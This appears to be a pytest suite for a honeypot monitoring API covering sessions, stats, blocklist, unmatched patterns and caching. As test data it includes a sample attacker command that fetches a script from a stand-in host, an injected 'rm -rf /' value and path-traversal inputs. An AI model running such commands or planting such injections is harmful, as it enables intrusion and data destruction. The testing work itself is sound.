"""Tests for hp-api, against fake DynamoDB (moto) through FastAPI's test client."""

from __future__ import annotations

import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from datetime import UTC, datetime, timedelta
from decimal import Decimal
from pathlib import Path

import boto3
import pytest
from fastapi.testclient import TestClient
from moto import mock_aws

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from app import cache, data, main

NOW = datetime(2026, 12, 5, 12, 0, tzinfo=UTC)
TODAY = "2026-12-05"


def _gsi(name, hash_key, range_key, include=None):
    projection = (
        {"ProjectionType": "INCLUDE", "NonKeyAttributes": include}
        if include
        else {"ProjectionType": "ALL"}
    )
    return {
        "IndexName": name,
        "KeySchema": [
            {"AttributeName": hash_key, "KeyType": "HASH"},
            {"AttributeName": range_key, "KeyType": "RANGE"},
        ],
        "Projection": projection,
    }


def _create_tables(db):
    """The four tables the API reads, with the keys and indexes of infra/live/hub/tables."""
    db.create_table(
        TableName="hp-sessions",
        BillingMode="PAY_PER_REQUEST",
        KeySchema=[{"AttributeName": "session_id", "KeyType": "HASH"}],
        AttributeDefinitions=[
            {"AttributeName": n, "AttributeType": "S"}
            for n in ("session_id", "day", "start_ts", "src_ip")
        ],
        GlobalSecondaryIndexes=[
            _gsi("by-day", "day", "start_ts"),
            _gsi(
                "by-ip",
                "src_ip",
                "start_ts",
                ["sensor", "gated", "verified", "analysis"],
            ),
        ],
    )
    db.create_table(
        TableName="hp-events",
        BillingMode="PAY_PER_REQUEST",
        KeySchema=[
            {"AttributeName": "session_id", "KeyType": "HASH"},
            {"AttributeName": "event_key", "KeyType": "RANGE"},
        ],
        AttributeDefinitions=[
            {"AttributeName": "session_id", "AttributeType": "S"},
            {"AttributeName": "event_key", "AttributeType": "S"},
        ],
    )
    db.create_table(
        TableName="hp-attackers",
        BillingMode="PAY_PER_REQUEST",
        KeySchema=[{"AttributeName": "ip", "KeyType": "HASH"}],
        AttributeDefinitions=[
            {"AttributeName": "ip", "AttributeType": "S"},
            {"AttributeName": "kind", "AttributeType": "S"},
            {"AttributeName": "attacker_score", "AttributeType": "N"},
            {"AttributeName": "block_status", "AttributeType": "S"},
            {"AttributeName": "block_expires_at", "AttributeType": "S"},
        ],
        GlobalSecondaryIndexes=[
            _gsi("by-score", "kind", "attacker_score"),
            _gsi(
                "blocked",
                "block_status",
                "block_expires_at",
                ["attacker_score", "block_reason", "block_added_at", "country"],
            ),
        ],
    )
    db.create_table(
        TableName="hp-unmatched",
        BillingMode="PAY_PER_REQUEST",
        KeySchema=[
            {"AttributeName": "pattern_hash", "KeyType": "HASH"},
            {"AttributeName": "item", "KeyType": "RANGE"},
        ],
        AttributeDefinitions=[
            {"AttributeName": "pattern_hash", "AttributeType": "S"},
            {"AttributeName": "item", "AttributeType": "S"},
            {"AttributeName": "kind", "AttributeType": "S"},
            {"AttributeName": "count", "AttributeType": "N"},
        ],
        GlobalSecondaryIndexes=[
            _gsi(
                "by-count",
                "kind",
                "count",
                ["pattern", "ip_count", "first_seen", "last_seen"],
            )
        ],
    )


@pytest.fixture
def db(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    monkeypatch.setattr(main, "_now", lambda: NOW)
    with mock_aws():
        data._dynamodb = None
        cache.clear()
        resource = boto3.resource("dynamodb")
        _create_tables(resource)
        yield resource
        data._dynamodb = None
        cache.clear()


@pytest.fixture
def client(db):
    return TestClient(main.app)


def _session(n, day=TODAY, sensor="euw1", gated=False, **extra):
    hour = 8 + n
    item = {
        "session_id": f"{sensor}-{n:012x}",
        "sensor": sensor,
        "src_ip": f"203.0.113.{n}",
        "day": day,
        "start_ts": f"{day}T{hour:02d}:00:00.000000Z",
        "last_event_ts": f"{day}T{hour:02d}:02:00.000000Z",
        "duration_s": Decimal("120.5"),
        "status": "closed",
        "geo": {"country": "NL", "lat": Decimal("52.37"), "lon": Decimal("4.89")},
        "login_success": gated,
        "commands_count": 2 if gated else 0,
        "downloads_count": 0,
        "gated": gated,
        "schema_version": 1,
    }
    item.update(extra)
    return item


def _put(db, table, *items):
    with db.Table(table).batch_writer() as batch:
        for item in items:
            batch.put_item(Item=item)


TECHNIQUES = [
    {
        "id": "T1105",
        "name": "Ingress Tool Transfer",
        "tactic": "command-and-control",
        "evidence": "wget http://198.51.100.7/x.sh",
    },
    {
        "id": "T1082",
        "name": "System Information Discovery",
        "tactic": "discovery",
        "evidence": "uname -a",
    },
]


# --- /health ------------------------------------------------------------------


def test_health_needs_no_aws(client):
    assert client.get("/health").json() == {"status": "ok"}


# --- /sessions ----------------------------------------------------------------


def test_sessions_are_newest_first_and_plain_json(db, client):
    _put(db, "hp-sessions", _session(1), _session(2), _session(3, day="2026-12-04"))
    body = client.get("/sessions").json()
    assert body["day"] == TODAY
    assert [s["session_id"] for s in body["items"]] == [
        "euw1-000000000002",
        "euw1-000000000001",
    ]
    assert (
        body["items"][0]["duration_s"] == 120.5
        and body["items"][0]["geo"]["lat"] == 52.37
    )
    assert body["next_cursor"] is None


def test_sessions_filter_by_sensor_and_gate(db, client):
    _put(db, "hp-sessions", _session(1), _session(2, sensor="use1", gated=True))
    assert [
        s["sensor"] for s in client.get("/sessions?sensor=use1").json()["items"]
    ] == ["use1"]
    assert [s["gated"] for s in client.get("/sessions?gated=true").json()["items"]] == [
        True
    ]


def test_sessions_page_through_with_the_cursor(db, client):
    _put(db, "hp-sessions", *[_session(n) for n in range(1, 6)])
    seen, cursor = [], None
    for _ in range(5):
        url = "/sessions?limit=2" + (f"&cursor={cursor}" if cursor else "")
        body = client.get(url).json()
        seen += [s["session_id"] for s in body["items"]]
        cursor = body["next_cursor"]
        if not cursor:
            break
    assert seen == [f"euw1-{n:012x}" for n in (5, 4, 3, 2, 1)]


def _gated_day(db, gated_numbers, total=12):
    """`total` sessions today, gated only where listed (1 is the oldest)."""
    _put(
        db,
        "hp-sessions",
        *[_session(n, gated=n in gated_numbers) for n in range(1, total + 1)],
    )


def test_a_filtered_list_reads_past_pages_with_no_match(db, client, monkeypatch):
    # The newest 9 sessions don't pass the gate: on its own, the first page
    # of 2 would come back empty (Grafana's "unable to merge fields").
    monkeypatch.setattr(data, "FILTER_PAGE", 2)
    _gated_day(db, {1, 3})
    body = client.get("/sessions?gated=true&limit=200").json()
    assert [s["session_id"] for s in body["items"]] == [
        "euw1-000000000003",
        "euw1-000000000001",
    ]
    assert body["next_cursor"] is None


def test_a_filtered_list_pages_without_gaps_or_repeats(db, client, monkeypatch):
    # Pages of 4 hold more matches than a request of 2 asks for: the cursor
    # must carry on after the last one returned, not after the page.
    monkeypatch.setattr(data, "FILTER_PAGE", 4)
    _gated_day(db, {2, 4, 5, 6, 7, 9, 11, 12})
    seen, cursor = [], None
    for _ in range(10):
        url = "/sessions?gated=true&limit=2" + (f"&cursor={cursor}" if cursor else "")
        body = client.get(url).json()
        assert len(body["items"]) <= 2
        seen += [s["session_id"] for s in body["items"]]
        cursor = body["next_cursor"]
        if not cursor:
            break
    assert seen == [f"euw1-{n:012x}" for n in (12, 11, 9, 7, 6, 5, 4, 2)]


def test_a_filtered_list_stops_at_its_read_cap(db, client, monkeypatch):
    monkeypatch.setattr(data, "FILTER_PAGE", 2)
    monkeypatch.setattr(data, "MAX_FILTERED_READ", 4)
    _gated_day(db, {1})
    first = client.get("/sessions?gated=true").json()
    assert first["items"] == [] and first["next_cursor"]  # 4 read, none matched

    found, cursor = [], first["next_cursor"]
    while cursor:
        body = client.get(f"/sessions?gated=true&cursor={cursor}").json()
        found += [s["session_id"] for s in body["items"]]
        cursor = body["next_cursor"]
    assert found == ["euw1-000000000001"]


def test_sessions_leave_out_the_evidence(db, client):
    _put(
        db,
        "hp-sessions",
        _session(
            1, gated=True, analysis={"session_score": 30, "techniques": TECHNIQUES}
        ),
    )
    techniques = client.get("/sessions").json()["items"][0]["analysis"]["techniques"]
    assert [t["id"] for t in techniques] == ["T1105", "T1082"]
    assert all("evidence" not in t for t in techniques)


@pytest.mark.parametrize(
    "query, status",
    [
        ("day=2026-13-01", 422),  # not a real date
        ("day=yesterday", 422),
        ("sensor=EUW1;drop", 422),
        ("limit=0", 422),
        ("limit=201", 422),
        ("cursor=!!!", 400),
        ("cursor=eyJ4IjoxfQ", 400),  # {"x":1}: valid JSON, wrong keys
    ],
)
def test_sessions_reject_bad_input(client, query, status):
    assert client.get(f"/sessions?{query}").status_code == status


def test_a_cursor_only_works_for_its_own_day(db, client):
    _put(db, "hp-sessions", *[_session(n) for n in range(1, 4)])
    cursor = client.get("/sessions?limit=1").json()["next_cursor"]
    assert client.get(f"/sessions?day=2026-12-04&cursor={cursor}").status_code == 400


# --- /sessions/{id} -------------------------------------------------------------


def test_session_detail_has_its_events_in_order_and_the_evidence(db, client):
    session = _session(1, gated=True, analysis={"techniques": TECHNIQUES})
    _put(db, "hp-sessions", session)
    _put(
        db,
        "hp-events",
        *[
            {
                "session_id": session["session_id"],
                "event_key": f"{TODAY}T08:00:0{n}.000000Z#cowrie.command.input#{n:08x}",
                "eventid": "cowrie.command.input",
                "data": {"input": f"cmd {n}"},
            }
            for n in (3, 1, 2)
        ],
    )
    body = client.get(f"/sessions/{session['session_id']}").json()
    assert [e["data"]["input"] for e in body["events"]] == ["cmd 1", "cmd 2", "cmd 3"]
    assert body["events_truncated"] is False
    assert (
        body["analysis"]["techniques"][0]["evidence"] == "wget http://198.51.100.7/x.sh"
    )


def test_session_events_are_capped(db, client, monkeypatch):
    monkeypatch.setattr(data, "MAX_EVENTS", 2)
    session = _session(1)
    _put(db, "hp-sessions", session)
    _put(
        db,
        "hp-events",
        *[
            {"session_id": session["session_id"], "event_key": f"k{n}"}
            for n in range(5)
        ],
    )
    body = client.get(f"/sessions/{session['session_id']}").json()
    assert len(body["events"]) == 2 and body["events_truncated"] is True


def test_unknown_session_is_404_and_bad_ids_422(db, client):
    assert client.get("/sessions/euw1-abc").status_code == 404
    assert client.get("/sessions/..%2F..%2Fetc").status_code in (404, 422)
    assert client.get("/sessions/EUW1-XYZ").status_code == 422


# --- /stats -------------------------------------------------------------------


def test_stats_add_up_the_window(db, client):
    _put(
        db,
        "hp-sessions",
        _session(1, gated=True, analysis={"techniques": TECHNIQUES}),
        _session(
            2,
            sensor="use1",
            gated=True,
            analysis={"techniques": TECHNIQUES[:1]},
            geo={"country": "CN"},
            downloads_count=1,
        ),
        _session(3, sensor="use1", src_ip="203.0.113.2", geo={"country": "CN"}),
        _session(4, day="2026-11-30"),  # outside a 2-day window
    )
    body = client.get("/stats?days=2").json()
    assert body["window"] == {"from": "2026-12-04", "to": TODAY, "days": 2}
    assert body["totals"] == {
        "sessions": 3,
        "gated_sessions": 2,
        "login_success": 2,
        "commands": 4,
        "downloads": 1,
        "unique_ips": 2,
    }
    assert body["by_sensor"] == [
        {"sensor": "euw1", "sessions": 1, "gated": 1},
        {"sensor": "use1", "sessions": 2, "gated": 1},
    ]
    assert body["by_day"] == [
        {"day": TODAY, "sensor": "euw1", "sessions": 1},
        {"day": TODAY, "sensor": "use1", "sessions": 2},
    ]
    assert body["by_country"] == [
        {"country": "CN", "sessions": 2},
        {"country": "NL", "sessions": 1},
    ]
    assert body["top_techniques"] == [
        {"id": "T1105", "name": "Ingress Tool Transfer", "sessions": 2},
        {"id": "T1082", "name": "System Information Discovery", "sessions": 1},
    ]
    assert body["truncated"] is False and body["schema_version"] == 1


def test_stats_sensor_health_lists_every_sensor(db, client):
    _put(db, "hp-sessions", _session(1, last_event_ts=f"{TODAY}T11:30:00.000000Z"))
    health = {h["sensor"]: h for h in client.get("/stats").json()["sensor_health"]}
    assert set(health) == {"use1", "euw1", "aps1"}
    assert health["euw1"]["minutes_since"] == 30
    assert health["aps1"] == {
        "sensor": "aps1",
        "last_event_at": None,
        "minutes_since": None,
    }


def test_stats_top_attackers_are_recent_and_highest_first(db, client):
    _put(
        db,
        "hp-attackers",
        {
            "ip": "203.0.113.1",
            "kind": "attacker",
            "attacker_score": 85,
            "country": "NL",
            "sensors_seen": ["euw1"],
            "last_seen": f"{TODAY}T08:00:00Z",
        },
        {
            "ip": "203.0.113.2",
            "kind": "attacker",
            "attacker_score": 40,
            "country": "CN",
            "sensors_seen": ["use1", "aps1"],
            "last_seen": "2026-12-04T08:00:00Z",
        },
        {
            "ip": "203.0.113.3",
            "kind": "attacker",
            "attacker_score": 99,
            "country": "US",
            "sensors_seen": ["use1"],
            "last_seen": "2026-11-01T08:00:00Z",
        },  # too old
    )
    top = client.get("/stats?days=7").json()["top_attackers"]
    assert [a["ip"] for a in top] == ["203.0.113.1", "203.0.113.2"]
    assert top[0] == {
        "ip": "203.0.113.1",
        "attacker_score": 85,
        "country": "NL",
        "sensors_seen": ["euw1"],
    }


def test_stats_reading_is_capped(db, client, monkeypatch):
    monkeypatch.setattr(data, "MAX_STATS_SESSIONS", 2)
    _put(db, "hp-sessions", *[_session(n) for n in range(1, 5)])
    body = client.get("/stats?days=1").json()
    assert body["totals"]["sessions"] == 2 and body["truncated"] is True


def test_stats_keep_days_before_yesterday_for_15_minutes(db, client, monkeypatch):
    clock = [1000.0]
    monkeypatch.setattr(cache.time, "monotonic", lambda: clock[0])
    _put(db, "hp-sessions", _session(1, day="2026-12-02"), _session(2))
    assert client.get("/stats?days=7").json()["totals"]["sessions"] == 2

    _put(
        db,
        "hp-sessions",
        _session(3, day="2026-12-02"),  # settled: kept for 15 minutes
        _session(4, day="2026-12-04"),  # yesterday: read again every time
        _session(5),  # today
    )
    clock[0] += 61
    body = client.get("/stats?days=7").json()
    assert body["totals"]["sessions"] == 4
    assert {"day": "2026-12-02", "sensor": "euw1", "sessions": 1} in body["by_day"]

    clock[0] += 15 * 60
    assert client.get("/stats?days=7").json()["totals"]["sessions"] == 5


def test_stats_cap_holds_with_kept_days(db, client, monkeypatch):
    monkeypatch.setattr(data, "MAX_STATS_SESSIONS", 3)
    _put(
        db,
        "hp-sessions",
        *[_session(n, day="2026-12-01") for n in (1, 2)],
        *[_session(n, day="2026-12-02") for n in (3, 4)],
    )
    body = client.get("/stats?days=7").json()
    assert body["totals"]["sessions"] == 3 and body["truncated"] is True


def test_stats_parts_add_up_like_one_pass():
    sessions = [
        _session(1, gated=True, analysis={"techniques": TECHNIQUES}),
        _session(2, sensor="use1", day="2026-12-04", geo={"country": "CN"}),
        _session(3, sensor="use1", src_ip="203.0.113.1", downloads_count=2),
    ]
    window = ["2026-12-04", TODAY]
    one_pass = main.stats.summarize(sessions, window, main.SENSORS, NOW)
    parts = [main.stats.day_part(sessions[:1]), main.stats.day_part(sessions[1:])]
    assert main.stats.combine(parts, window, main.SENSORS, NOW) == one_pass
    assert one_pass["totals"]["unique_ips"] == 2  # counted once across parts


@pytest.mark.parametrize("days", [0, 31, -1])
def test_stats_window_is_bounded(client, days):
    assert client.get(f"/stats?days={days}").status_code == 422


# --- /blocklist ---------------------------------------------------------------


def _attacker(ip, score, status, expires):
    return {
        "ip": ip,
        "kind": "attacker",
        "attacker_score": score,
        "block_status": status,
        "block_reason": f"attacker_score {score} >= 70",
        "block_added_at": "2026-12-01T08:18:12Z",
        "block_expires_at": expires,
        "country": "NL",
    }


def test_blocklist_has_only_active_unexpired_entries(db, client):
    later = (NOW + timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    _put(
        db,
        "hp-attackers",
        _attacker("203.0.113.1", 85, "active", later),
        _attacker("203.0.113.2", 95, "active", later),
        _attacker(
            "203.0.113.3", 90, "active", "2026-12-01T00:00:00.000000Z"
        ),  # expired
        _attacker("203.0.113.4", 99, "lifted", later),
    )
    body = client.get("/blocklist").json()
    assert [e["ip"] for e in body["entries"]] == ["203.0.113.2", "203.0.113.1"]
    assert body["entries"][1] == {
        "ip": "203.0.113.1",
        "attacker_score": 85,
        "reason": "attacker_score 85 >= 70",
        "added_at": "2026-12-01T08:18:12Z",
        "expires_at": later,
    }
    text = client.get("/blocklist?format=txt")
    assert text.headers["content-type"].startswith("text/plain")
    assert text.text == "203.0.113.2\n203.0.113.1\n"


def test_blocklist_skips_anything_that_isnt_an_ip(db, client):
    later = (NOW + timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    _put(db, "hp-attackers", _attacker("not-an-ip; rm -rf /", 90, "active", later))
    assert client.get("/blocklist?format=txt").text == ""


def test_blocklist_format_is_checked(client):
    assert client.get("/blocklist?format=csv").status_code == 422


# --- /unmatched ----------------------------------------------------------------


def test_unmatched_has_coverage_and_top_patterns(db, client):
    _put(
        db,
        "hp-unmatched",
        {
            "pattern_hash": "_coverage",
            "item": "summary",
            "matched_commands": 43,
            "total_commands": 50,
        },
        {
            "pattern_hash": "a" * 16,
            "item": "summary",
            "kind": "pattern",
            "pattern": "cd <PATH>",
            "count": 3,
            "ip_count": 2,
            "last_seen": "2026-12-05T08:00:00Z",
        },
        {
            "pattern_hash": "b" * 16,
            "item": "summary",
            "kind": "pattern",
            "pattern": "ls -la",
            "count": 9,
            "ip_count": 4,
            "last_seen": "2026-12-05T09:00:00Z",
        },
        {"pattern_hash": "b" * 16, "item": "ip#203.0.113.1"},  # a marker, not a pattern
    )
    body = client.get("/unmatched?limit=1").json()
    assert body["coverage"] == {
        "matched_commands": 43,
        "total_commands": 50,
        "pct": 86.0,
    }
    assert body["patterns"] == [
        {
            "pattern": "ls -la",
            "count": 9,
            "ip_count": 4,
            "last_seen": "2026-12-05T09:00:00Z",
        }
    ]


def test_unmatched_with_nothing_yet(client):
    body = client.get("/unmatched").json()
    assert body["coverage"]["pct"] == 0.0 and body["patterns"] == []


# --- caching and failures ---------------------------------------------------------


def test_responses_are_cached_for_60_seconds(db, client, monkeypatch):
    clock = [1000.0]
    monkeypatch.setattr(cache.time, "monotonic", lambda: clock[0])
    _put(db, "hp-sessions", _session(1))
    assert len(client.get("/sessions").json()["items"]) == 1
    _put(db, "hp-sessions", _session(2))
    clock[0] += 59
    assert len(client.get("/sessions").json()["items"]) == 1  # still cached
    clock[0] += 2
    assert len(client.get("/sessions").json()["items"]) == 2  # refreshed


def test_requests_together_share_one_read():
    cache.clear()
    reads = []
    started, release = threading.Event(), threading.Event()

    def slow_read():
        reads.append(1)
        started.set()
        release.wait(5)
        return "value"

    with ThreadPoolExecutor(6) as pool:
        first = pool.submit(cache.get_or_compute, ("shared",), slow_read)
        assert started.wait(5)
        others = [
            pool.submit(cache.get_or_compute, ("shared",), slow_read) for _ in range(5)
        ]
        release.set()
        results = [f.result(5) for f in [first, *others]]
    assert results == ["value"] * 6 and len(reads) == 1
    cache.clear()


def test_a_failed_read_is_not_kept_or_shared():
    cache.clear()
    attempts = []

    def flaky():
        attempts.append(1)
        if len(attempts) == 1:
            raise RuntimeError("DynamoDB is down")
        return "ok"

    with pytest.raises(RuntimeError):
        cache.get_or_compute(("flaky",), flaky)
    assert cache.get_or_compute(("flaky",), flaky) == "ok"  # read again
    cache.clear()


def test_the_cache_stays_bounded(monkeypatch):
    monkeypatch.setattr(cache, "MAX_ENTRIES", 3)
    cache.clear()
    for n in range(10):
        cache.get_or_compute(("k", n), lambda n=n: n)
    assert len(cache._entries) == 3
    cache.clear()


def test_a_missing_table_is_503_without_details(db, client, monkeypatch):
    monkeypatch.setattr(data, "SESSIONS_TABLE", "no-such-table")
    response = client.get("/sessions")
    assert response.status_code == 503
    assert response.json() == {"detail": "the data store is unavailable"}
    assert "no-such-table" not in response.text
